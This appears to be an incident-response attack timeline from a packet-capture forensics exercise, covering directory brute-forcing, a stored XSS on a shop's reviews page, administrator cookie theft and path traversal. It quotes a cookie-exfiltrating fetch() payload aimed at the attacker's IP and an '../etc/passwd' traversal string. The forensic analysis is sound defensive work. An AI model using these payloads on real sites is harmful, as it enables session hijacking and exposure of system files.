# Attack Timeline

All times UTC. Attacker: `111.224.180.128`. Web server: `73.124.17.52`. Administrator: `135.143.142.5`. Rows marked `n/a` have no timestamp collected yet; add the UTC time of the listed frame from Wireshark.

| Timestamp (UTC) | Event / Phase | Source -> Destination | Technical Details |
|---|---|---|---|
| n/a (capture-relative 688.39 s onward) | Reconnaissance: directory brute-forcing | 111.224.180.128 -> 73.124.17.52 | High-rate GET requests (for example `/.bash_history`, `/.passwd`, `/.htpasswd`, mostly `404`); `User-Agent: gobuster/3.6`, `Host: shopsphere.com` (`tcp.stream eq 33`) |
| n/a (capture-relative 1115.14 s, before 12:09:50) | Initial Access: XSS payload injected | 111.224.180.128 -> 73.124.17.52 | Frame 10058, POST with URL-encoded `review` parameter stored on `/reviews.php`; payload `fetch('http://111.224.180.128/' + document.cookie)` |
| 2024-03-29 12:09:50 | Execution / Credential Access: administrator opens the injected page | 135.143.142.5 -> 73.124.17.52 | Frame 10106, `/reviews.php`; script reads `document.cookie`; session ID in the `Cookie` header |
| n/a (after frame 10106) | Discovery: path traversal on admin script | 111.224.180.128 -> 73.124.17.52 | Frame 10270, `/admin/log_viewer.php`, `file=../../../../../etc/passwd` |

